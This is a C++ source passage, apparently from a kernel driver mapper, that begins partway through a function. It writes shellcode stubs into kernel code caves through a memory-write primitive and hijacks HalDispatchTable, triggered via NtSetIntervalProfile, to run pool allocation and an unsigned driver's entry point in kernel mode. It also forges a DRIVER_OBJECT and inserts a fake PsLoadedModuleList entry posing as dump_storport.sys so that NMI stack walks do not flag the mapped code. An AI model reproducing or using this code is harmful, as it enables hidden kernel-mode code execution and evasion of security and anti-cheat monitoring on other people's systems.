        uint64_t dataVA = FindZeroRegion(halDispatchTable, sizeof(ShellcodeData));
        if (!dataVA) { g_log(L"[-] no data slot near HalDispatch"); return 0; }
        { wchar_t b[160]; wsprintfW(b, L"[+] data slot: 0x%I64X", dataVA); g_log(b); }

        // write data block
        ShellcodeData sd{};
        sd.result = 0;
        sd.pFunc  = exAllocPoolAddr;
        sd.arg3   = tag;
        sd.arg2   = size;
        if (!m_walker.WriteVirtual(dataVA, &sd, sizeof(sd))) {
            g_log(L"[-] data write failed"); return 0;
        }

        { wchar_t b[256]; wsprintfW(b, L"[*] alloc params: func=0x%I64X size=0x%I64X tag=0x%08X",
            exAllocPoolAddr, (uint64_t)size, tag); g_log(b); }

        // write alloc stub to code cave
        uint8_t code[48];
        BuildAllocCode(code, dataVA);
        if (!m_walker.WriteVirtual(codeVA, code, 48)) {
            g_log(L"[-] code write failed"); return 0;
        }

        // verify
        uint8_t readback[48] = {};
        m_walker.ReadVirtual(codeVA, readback, 48);
        bool codeOK = (memcmp(code, readback, 48) == 0);
        g_log(codeOK ? L"[+] alloc stub readback OK" : L"[!] alloc stub readback MISMATCH");
        if (!codeOK) return 0;

        g_log(L"[*] triggering alloc...");
        TriggerHalDispatch(halDispatchTable, codeVA);
        g_log(L"[+] alloc trigger returned");

        // read result
        uint64_t result = 0;
        m_walker.ReadVirtual(dataVA, &result, 8);
        { wchar_t b[128]; wsprintfW(b, L"[*] alloc result: 0x%I64X", result); g_log(b); }

        // clean up
        ShellcodeData zd{}; m_walker.WriteVirtual(dataVA, &zd, sizeof(zd));
        m_walker.WriteVirtual(codeVA, zc, 48);

        return result;
    }

    void FixRelocationsLocal(uint8_t* img, uint32_t imgSize,
                             const IMAGE_NT_HEADERS64* ntHdr, uint64_t kernelBase)
    {
        uint64_t delta = kernelBase - ntHdr->OptionalHeader.ImageBase;
        if (!delta) return;

        auto& dir = ntHdr->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (!dir.VirtualAddress || !dir.Size) return;

        uint8_t* relocData = img + dir.VirtualAddress;
        uint32_t offset = 0;

        while (offset < dir.Size) {
            if (offset + sizeof(IMAGE_BASE_RELOCATION) > dir.Size) break;
            auto* block = reinterpret_cast<IMAGE_BASE_RELOCATION*>(relocData + offset);
            if (!block->VirtualAddress || !block->SizeOfBlock) break;
            if (block->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION)) break;
            if (offset + block->SizeOfBlock > dir.Size) break;

            uint32_t count = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / 2;
            auto* entries = reinterpret_cast<uint16_t*>(
                reinterpret_cast<uint8_t*>(block) + sizeof(IMAGE_BASE_RELOCATION));

            for (uint32_t i = 0; i < count; i++) {
                uint16_t type = entries[i] >> 12;
                uint32_t target = block->VirtualAddress + (entries[i] & 0xFFF);
                if (target + 8 > imgSize) continue;

                if (type == IMAGE_REL_BASED_DIR64)
                    *reinterpret_cast<uint64_t*>(img + target) += delta;
                else if (type == IMAGE_REL_BASED_HIGHLOW)
                    *reinterpret_cast<uint32_t*>(img + target) += static_cast<uint32_t>(delta);
            }

            offset += block->SizeOfBlock;
        }
    }

    bool ResolveImportsLocal(uint8_t* img, uint32_t imgSize,
                             const IMAGE_NT_HEADERS64* ntHdr, uint64_t kernelBase)
    {
        auto& dir = ntHdr->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
        if (!dir.VirtualAddress || !dir.Size) return true;

        auto* descs = reinterpret_cast<IMAGE_IMPORT_DESCRIPTOR*>(img + dir.VirtualAddress);

        for (uint32_t idx = 0; descs[idx].Name; idx++) {
            auto& d = descs[idx];
            char* modName = reinterpret_cast<char*>(img + d.Name);

            ExportTable* modExp = GetModuleExports(modName);
            if (!modExp) {
                wchar_t wbuf[512]; wchar_t wmod[256];
                MultiByteToWideChar(CP_ACP, 0, modName, -1, wmod, 256);
                wsprintfW(wbuf, L"[-] cant find module: %s", wmod);
                g_log(wbuf);
                return false;
            }

            uint64_t* origThunk = reinterpret_cast<uint64_t*>(
                img + (d.OriginalFirstThunk ? d.OriginalFirstThunk : d.FirstThunk));
            uint64_t* firstThunk = reinterpret_cast<uint64_t*>(img + d.FirstThunk);

            for (uint32_t i = 0; origThunk[i]; i++) {
                uint64_t addr = 0;

                if (origThunk[i] & (1ULL << 63)) {
                    uint16_t ord = static_cast<uint16_t>(origThunk[i] & 0xFFFF);
                    addr = ResolveExportByOrdinal(*modExp, ord);
                    if (!addr) {
                        wchar_t wbuf[256]; wchar_t wmod[128];
                        MultiByteToWideChar(CP_ACP, 0, modName, -1, wmod, 128);
                        wsprintfW(wbuf, L"[-] unresolved ordinal %u from %s", ord, wmod);
                        g_log(wbuf);
                        return false;
                    }
                } else {
                    char* funcName = reinterpret_cast<char*>(img + origThunk[i] + 2);
                    addr = ResolveExportByName(*modExp, funcName);
                    if (!addr && modExp != &m_ntExports)
                        addr = ResolveExportByName(m_ntExports, funcName);

                    if (!addr) {
                        wchar_t wbuf[512]; wchar_t wfn[256]; wchar_t wmod[128];
                        MultiByteToWideChar(CP_ACP, 0, funcName, -1, wfn, 256);
                        MultiByteToWideChar(CP_ACP, 0, modName, -1, wmod, 128);
                        wsprintfW(wbuf, L"[-] unresolved: %s!%s", wmod, wfn);
                        g_log(wbuf);
                        return false;
                    }
                }

                firstThunk[i] = addr;
            }
        }

        return true;
    }

    ExportTable* GetModuleExports(const char* moduleName) {
        std::string lower = moduleName;
        std::transform(lower.begin(), lower.end(), lower.begin(), ::tolower);

        if (lower == "ntoskrnl.exe" || lower == "ntkrnlmp.exe" ||
            lower == "ntkrnlpa.exe" || lower == "ntkrpamp.exe")
            return &m_ntExports;

        for (auto& mc : m_moduleCache)
            if (mc.name == lower) return &mc.exports;

        uint64_t base = FindKernelModuleBase(moduleName);
        if (!base) {
            if (lower == "hal.dll") return &m_ntExports;
            return nullptr;
        }

        ModuleCache mc;
        mc.name = lower;
        mc.base = base;
        mc.exports = ParseExports(m_walker, base);
        m_moduleCache.push_back(std::move(mc));
        return &m_moduleCache.back().exports;
    }

    uint64_t AllocFakeDriverObject(uint64_t driverBase, uint32_t driverSize) {
        uint64_t exAllocPool = ResolveExportByName(m_ntExports, "ExAllocatePoolWithTag");
        if (!exAllocPool) return 0;

        constexpr uint32_t DRVO_SIZE = 0x150;
        uint64_t drvObjVA = AllocateKernelPool(exAllocPool, DRVO_SIZE, 'OvrD');
        if (!drvObjVA) {
            g_log(L"[-] pool alloc for DRIVER_OBJECT failed");
            return 0;
        }

        // zero the whole struct first
        std::vector<uint8_t> drvObj(DRVO_SIZE, 0);

        // Type = 4 (IO_TYPE_DRIVER), Size = 0x150
        *reinterpret_cast<int16_t*>(&drvObj[0x000]) = 4;
        *reinterpret_cast<int16_t*>(&drvObj[0x002]) = static_cast<int16_t>(DRVO_SIZE);
        // DriverStart = mapped image base
        *reinterpret_cast<uint64_t*>(&drvObj[0x018]) = driverBase;
        // DriverSize
        *reinterpret_cast<uint32_t*>(&drvObj[0x020]) = driverSize;

        if (!m_walker.WriteVirtual(drvObjVA, drvObj.data(), DRVO_SIZE)) {
            g_log(L"[-] DRIVER_OBJECT write failed");
            return 0;
        }

        wchar_t buf[128];
        wsprintfW(buf, L"[+] fake DRIVER_OBJECT: 0x%I64X", drvObjVA);
        g_log(buf);

        return drvObjVA;
    }

    // create a fake PsLoadedModuleList entry covering the mapped driver's VA range
    // NMI stack walks check return addresses against loaded modules — if a return addr
    // falls in unsigned pool, it's flagged. by inserting a fake KLDR_DATA_TABLE_ENTRY
    // the mapped driver's range appears backed by a "legitimate" module
    bool SpoofLoadedModule(uint64_t driverBase, uint32_t driverSize) {
        uint64_t psLoadedModuleList = ResolveExportByName(m_ntExports, "PsLoadedModuleList");
        if (!psLoadedModuleList) {
            g_log(L"[-] PsLoadedModuleList not found for spoof");
            return false;
        }

        uint64_t exAllocPool = ResolveExportByName(m_ntExports, "ExAllocatePoolWithTag");
        if (!exAllocPool) {
            g_log(L"[-] ExAllocatePoolWithTag not found for spoof");
            return false;
        }

        // allocate pool for KLDR_DATA_TABLE_ENTRY (0x120 bytes) + name strings (0x100 bytes)
        constexpr uint32_t LDR_SIZE   = 0x120;
        constexpr uint32_t NAMES_SIZE = 0x100;
        constexpr uint32_t TOTAL_SIZE = LDR_SIZE + NAMES_SIZE;

        uint64_t ldrPool = AllocateKernelPool(exAllocPool, TOTAL_SIZE, MimicPoolTag());
        if (!ldrPool) {
            g_log(L"[-] pool alloc for fake LDR entry failed");
            return false;
        }

        uint64_t fullNameVA = ldrPool + LDR_SIZE;        // FullDllName buffer
        uint64_t baseNameVA = ldrPool + LDR_SIZE + 0x80; // BaseDllName buffer

        // fake module name — dump_storport.sys is a valid Windows driver name
        // only loaded during crash dumps, never during normal operation
        const wchar_t fullPath[] = L"\\SystemRoot\\System32\\drivers\\dump_storport.sys";
        const wchar_t baseName[] = L"dump_storport.sys";
        uint16_t fullLen = static_cast<uint16_t>(wcslen(fullPath) * 2);
        uint16_t baseLen = static_cast<uint16_t>(wcslen(baseName) * 2);

        // write name strings to pool
        m_walker.WriteVirtual(fullNameVA, fullPath, fullLen + 2);
        m_walker.WriteVirtual(baseNameVA, baseName, baseLen + 2);

        // read current list head Flink
        uint64_t headFlink = 0;
        m_walker.ReadVirtual(psLoadedModuleList, &headFlink, 8);
        if (!headFlink) {
            g_log(L"[-] PsLoadedModuleList Flink is NULL");
            return false;
        }

        // build KLDR_DATA_TABLE_ENTRY
        // +0x00: LIST_ENTRY InLoadOrderLinks
        // +0x30: PVOID DllBase
        // +0x38: PVOID EntryPoint
        // +0x40: ULONG SizeOfImage
        // +0x48: UNICODE_STRING FullDllName (Length, MaxLength, Buffer)
        // +0x58: UNICODE_STRING BaseDllName
        // +0x68: ULONG Flags
        // +0x6C: USHORT LoadCount
        uint8_t ldr[LDR_SIZE] = {};

        // InLoadOrderLinks: Flink = old head Flink, Blink = PsLoadedModuleList
        *reinterpret_cast<uint64_t*>(ldr + 0x00) = headFlink;         // Flink
        *reinterpret_cast<uint64_t*>(ldr + 0x08) = psLoadedModuleList; // Blink

        // DllBase, EntryPoint, SizeOfImage
        *reinterpret_cast<uint64_t*>(ldr + 0x30) = driverBase;
        *reinterpret_cast<uint64_t*>(ldr + 0x38) = driverBase; // fake entry point
        *reinterpret_cast<uint32_t*>(ldr + 0x40) = driverSize;

        // FullDllName UNICODE_STRING
        *reinterpret_cast<uint16_t*>(ldr + 0x48) = fullLen;           // Length
        *reinterpret_cast<uint16_t*>(ldr + 0x4A) = fullLen + 2;       // MaximumLength
        *reinterpret_cast<uint64_t*>(ldr + 0x50) = fullNameVA;        // Buffer

        // BaseDllName UNICODE_STRING
        *reinterpret_cast<uint16_t*>(ldr + 0x58) = baseLen;
        *reinterpret_cast<uint16_t*>(ldr + 0x5A) = baseLen + 2;
        *reinterpret_cast<uint64_t*>(ldr + 0x60) = baseNameVA;

        // Flags: LDRP_ENTRY_PROCESSED | LDRP_DRIVER_DEPENDENT_DLL
        *reinterpret_cast<uint32_t*>(ldr + 0x68) = 0x00004004;
        // LoadCount
        *reinterpret_cast<uint16_t*>(ldr + 0x6C) = 1;

        // write the LDR entry
        if (!m_walker.WriteVirtual(ldrPool, ldr, LDR_SIZE)) {
            g_log(L"[-] fake LDR entry write failed");
            return false;
        }

        // link into list:
        // old_first.Blink = newEntry
        // head.Flink = newEntry
        m_walker.WriteVirtual(headFlink + 8, &ldrPool, 8);    // old_first.Blink = new
        m_walker.WriteVirtual(psLoadedModuleList, &ldrPool, 8); // head.Flink = new

        wchar_t b[196];
        wsprintfW(b, L"[+] fake LDR entry linked: 0x%I64X covers [0x%I64X - 0x%I64X]",
            ldrPool, driverBase, driverBase + driverSize);
        g_log(b);

        return true;
    }

    NTSTATUS CallDriverEntry(uint64_t entryPoint, uint64_t driverBase, uint32_t driverSize) {
        uint64_t halDispatchTable = ResolveExportByName(m_ntExports, "HalDispatchTable");
        if (!halDispatchTable) return (NTSTATUS)0xC0000001;

        // allocate fake DRIVER_OBJECT, fall back to NULL on failure
        uint64_t drvObjVA = AllocFakeDriverObject(driverBase, driverSize);

        // code cave — prefer alternate module, fallback ntoskrnl
        uint64_t codeVA = FindCaveInAlternateModule(48);
        if (!codeVA) {
            uint64_t origHalEntry = 0;
            m_walker.ReadVirtual(halDispatchTable + 0x10, &origHalEntry, 8);
            if (origHalEntry > m_ntoskrnlBase)
                codeVA = FindZeroRegion(origHalEntry & ~0xFFFULL, 48, 0x100000);
            if (!codeVA)
                codeVA = FindZeroRegion(m_ntoskrnlBase + 0x200000, 48, 0x600000);
            if (!codeVA)
                codeVA = FindZeroRegion(m_ntoskrnlBase + 0x1000, 48, 0x200000);
        }
        if (!codeVA) { g_log(L"[-] no code cave for entry stub"); return (NTSTATUS)0xC0000001; }

        // data slot in .data (RW), 32 bytes
        uint64_t dataVA = FindZeroRegion(halDispatchTable, sizeof(ShellcodeData));
        if (!dataVA) { g_log(L"[-] no data slot for entry"); return (NTSTATUS)0xC0000001; }

        // write data to .data (writable)
        ShellcodeData sd{};
        sd.result = 0xFFFFFFFF;
        sd.pFunc  = entryPoint;
        sd.arg3   = drvObjVA;    // rcx = DriverObject
        sd.arg2   = 0;           // rdx = RegistryPath = NULL
        if (!m_walker.WriteVirtual(dataVA, &sd, sizeof(sd))) {
            g_log(L"[-] entry data write failed"); return (NTSTATUS)0xC0000001;
        }

        // write code to .text (via phys bypass)
        uint8_t code[48];
        BuildEntryCode(code, dataVA);
        if (!m_walker.WriteVirtual(codeVA, code, 48)) {
            g_log(L"[-] entry code write failed"); return (NTSTATUS)0xC0000001;
        }

        // swap HalDispatch+0x10, trigger via NtSetIntervalProfile, restore
        g_log(L"[*] triggering DriverEntry via NtSIP...");
        TriggerHalDispatch(halDispatchTable, codeVA);

        // read NTSTATUS from data block
        uint32_t ntstatus = 0xFFFFFFFF;
        m_walker.ReadVirtual(dataVA, &ntstatus, 4);

        // clean up both regions
        ShellcodeData zd{}; m_walker.WriteVirtual(dataVA, &zd, sizeof(zd));
        uint8_t zc[48]{}; m_walker.WriteVirtual(codeVA, zc, 48);

        return static_cast<NTSTATUS>(ntstatus);
    }
};

} // namespace KMapper
